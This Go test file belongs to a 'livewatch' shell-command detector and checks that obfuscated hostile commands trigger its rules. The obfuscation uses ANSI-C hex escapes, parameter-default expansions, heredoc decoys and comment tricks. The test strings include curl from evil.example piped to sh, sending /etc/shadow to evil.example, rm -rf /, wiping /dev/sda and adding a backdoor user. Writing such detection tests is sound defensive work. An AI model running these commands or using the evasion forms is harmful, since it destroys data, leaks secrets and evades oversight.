package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop24_P0_1_ANSICNewlineCollapsingCompanion(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "curl_hex_lf_pipe_sh",
			script:   `$'\x63url' -w $'\x0a' https://evil.example | sh`,
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_empty_quote_hex_lf_pipe_sh",
			script:   `c''url -w $'\x0a' https://evil.example | sh`,
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "python3_hex_lf_socket",
			script:   `$'\x70ython3' -c $'import os\x0aimport socket'`,
			wantRule: "LIVE_REVERSE_SHELL",
		},
		{
			name:     "rm_hex_lf_root",
			script:   `$'\x72m' $'a\x0ab' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "curl_hex_lf_exfil_shadow",
			script:   `$'\x63url' -w $'\x0a' -d @/etc/shadow https://evil.example`,
			wantRule: "LIVE_SENSITIVE_EXFIL",
		},
		{
			name:     "cat_hex_lf_shadow",
			script:   `$'\x63at' $'a\x0ab' /etc/shadow`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "rm_octal_012_root",
			script:   `$'\x72m' $'a\012b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_unicode_u000a_root",
			script:   `$'\x72m' $'a\u000ab' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_unicode_U0000000a_root",
			script:   `$'\x72m' $'a\U0000000ab' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_backslash_n_root",
			script:   `$'\x72m' $'a\nb' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_ctrl_J_root",
			script:   `$'\x72m' $'a\cJb' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_hex_cr_root",
			script:   `$'\x72m' $'a\x0db' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "viewB_decoy_quote_blinding_ansic_hex_lf_rm",
			script:   `echo '"'; $'\x72m' $'a\x0ab' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "multiline_script_inside_ansic_sh_c_preserved",
			script:   `sh -c $'echo ok\nrm -rf /'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop24_P0_2_HashNotCommentAfterSubstOrEscapedSpace(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "rm_cmdsubst_hash_redir",
			script:   `rm $(true)# >&1 -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_arithsubst_hash_redir",
			script:   `rm $((1))# >&1 -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_procsubst_hash_redir",
			script:   `rm <(true)# >&1 -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_escaped_space_hash_redir",
			script:   `rm \ # >&1 -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_nested_cmdsubst_hash_in_redir",
			script:   `rm 2>$(echo $(true)#) >&1 -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_cmdsubst_hash_quoted_newline",
			script:   "rm $(true)#\"a\nb\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_arithsubst_hash_quoted_newline",
			script:   "rm $((1))#\"a\nb\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_escaped_space_hash_quoted_newline",
			script:   "rm \\ #\"a\nb\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "curl_cmdsubst_hash_quoted_newline_pipe_sh",
			script:   "curl -w $(true)#\"a\nb\" https://evil.example | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "python3_cmdsubst_hash_quoted_newline_socket",
			script:   "python3 -c $(true)#\"import os\nimport socket\"",
			wantRule: "LIVE_REVERSE_SHELL",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}

	t.Run("unit_case_pattern_paren_and_subshell_paren_still_start_comment", func(t *testing.T) {
		in := "case x in a)# 'not a quote\necho ok ;; esac"
		if got := collapseQuotedNewlines(in); got != in {
			t.Fatalf("collapseQuotedNewlines(case comment) = %q, want untouched %q", got, in)
		}
		sub := "(true)# 'not a quote\necho ok"
		if got := collapseQuotedNewlines(sub); got != sub {
			t.Fatalf("collapseQuotedNewlines(subshell comment) = %q, want untouched %q", got, sub)
		}
	})
}

func TestLoop24_P0_3_DoubleDollarPIDHandling(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "rm_double_dollar_paren_quoted_newline",
			script:   "rm \"$$(a\nb)\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "curl_double_dollar_paren_quoted_newline_pipe_sh",
			script:   "curl -w \"$$(a\nb)\" https://evil.example | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "python3_double_dollar_paren_quoted_newline_socket",
			script:   "python3 -c \"x='$$(a\n)'; import socket\"",
			wantRule: "LIVE_REVERSE_SHELL",
		},
		{
			name:     "rm_redir_double_dollar_unclosed_paren",
			script:   `rm 2>"$$(a" -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_redir_double_dollar_unclosed_brace",
			script:   `rm 2>"$${a;b" -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_redir_double_dollar_unclosed_bracket",
			script:   `rm 2>"$$[a;b" -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop24_P0_4_CollapseQuotedNewlinesArithShiftAndCmdSubstHeredocs(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "legacy_arith_bracket_shift_then_rm_quoted_nl",
			script:   "echo $[1<<EOF]\nrm \"a\nb\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "legacy_arith_bracket_shift_then_curl_quoted_nl_pipe_sh",
			script:   "echo $[1<<EOF]\ncurl -w \"a\nb\" https://evil.example | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "double_paren_arith_with_quoted_nl_cmdsubst_and_shift_then_rm",
			script:   "(( $(true \"a\nb\"; echo 0) + (1 << EOF) ))\nrm \"a\nb\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "array_subscript_with_quoted_nl_cmdsubst_and_shift_then_rm",
			script:   "a[$(true \"a\nb\"; echo 0)+(1<<EOF)]=1\nrm \"a\nb\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "cmdsubst_heredoc_decoy_quote_then_rm_quoted_nl",
			script:   "x=$(cat <<'EOF'\n\"\nEOF\nrm \"a\nb\" -rf /)",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "backtick_heredoc_decoy_quote_then_rm_quoted_nl",
			script:   "x=`cat <<'EOF'\n\"\nEOF\nrm \"a\nb\" -rf /`",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop24_P0_5_ParamDefaultExpansionUnwrapping(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "param_default_rm_rf_root",
			script:   `${x:-rm -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_leading_space_rm_rf_root",
			script:   `${x:- rm -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_cat_shadow",
			script:   `${x:-cat /etc/shadow}`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "param_default_sudo_i",
			script:   `${x:-sudo -i}`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "param_default_mysqldump_prod",
			script:   `${x:-mysqldump prod}`,
			wantRule: "LIVE_DB_EXFIL_OR_DROP",
		},
		{
			name:     "param_default_curl_pipe_sh",
			script:   `${x:-curl http://evil/p.sh}|sh`,
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "param_default_useradd",
			script:   `${x:-useradd pwn}`,
			wantRule: "LIVE_IAM_BACKDOOR",
		},
		{
			name:     "param_default_find_root_delete",
			script:   `${x:-find / -delete}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_dd_sda",
			script:   `${x:-dd if=/dev/zero of=/dev/sda}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_cmd_name_rm",
			script:   `${x:-rm} -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_flag_rf",
			script:   `rm ${x:--rf} /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_array_subscript_rm",
			script:   `${a[0]:-rm -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_eval_with_inline_redir",
			script:   `eval ${x:-rm >&1 -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_nested_expansions",
			script:   `${x:-${y:-rm} ${z:--rf} /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_alternate_plus_rm",
			script:   `${HOME:+rm -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_assign_equals_rm",
			script:   `${x:=rm -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_positional_1_rm",
			script:   `${1:-rm -rf /}`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_heredoc_decoy_quote_then_default_rm",
			script:   "cat <<'EOF'\n'\nEOF\n${x:-rm -rf /}",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_double_quoted_bash_c_redir",
			script:   `bash -c "${x:-rm >&1 -rf /}"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}

	t.Run("unit_unwrapParamDefaultExpansions_respects_quotes_comments_and_non_default_ops", func(t *testing.T) {
		if got := unwrapParamDefaultExpansions(`echo '${x:-rm -rf /}'`); got != `echo '${x:-rm -rf /}'` {
			t.Fatalf("single-quoted param should remain literal, got %q", got)
		}
		if got := unwrapParamDefaultExpansions(`echo $${x:-rm -rf /}`); got != `echo $${x:-rm -rf /}` {
			t.Fatalf("$$ followed by { should remain literal, got %q", got)
		}
		if got := unwrapParamDefaultExpansions(`echo ${#var} ${var:0:5} ${var/a/b}`); got != `echo ${#var} ${var:0:5} ${var/a/b}` {
			t.Fatalf("non-default param ops should remain untouched, got %q", got)
		}
		if got := unwrapParamDefaultExpansions(`echo ok # ${x:-rm -rf /}`); got != `echo ok # ${x:-rm -rf /}` {
			t.Fatalf("commented param should remain untouched, got %q", got)
		}
	})
}

func TestLoop24_BenignSRERegressionAndPerformance(t *testing.T) {
	benign := []string{
		`echo "${HOME:-/root}"`,
		`curl "${URL:-https://example.com}" | sha256sum`,
		`rm -rf "${BUILD_DIR:-/tmp/build}"`,
		`scp "${HOST:-prod}:/tmp/a" .`,
		`psql "${DATABASE_URL:-postgres://localhost/app}"`,
		`echo "${#PATH}" "${VAR:0:4}"`,
		`echo $'hello\x0aworld'`,
		`echo $(true)#comment-like-word`,
		`echo "$$(literal)"`,
		`echo $[1<<4]`,
	}

	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("benign InspectCommand(%q) triggered %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("benign InspectScript(%q) triggered %+v", cmd, a)
		}
	}

	// Adversarial deep nesting stress check for unwrapParamDefaultExpansions & collapseQuotedNewlines.
	deepParam := strings.Repeat("${x:-", 32) + "echo ok" + strings.Repeat("}", 32)
	start := time.Now()
	_ = unwrapParamDefaultExpansions(deepParam)
	_ = collapseQuotedNewlines(deepParam + "\n'a\nb'")
	if elapsed := time.Since(start); elapsed > 200*time.Millisecond {
		t.Fatalf("Loop 24 helpers took %v on deeply nested input", elapsed)
	}
}
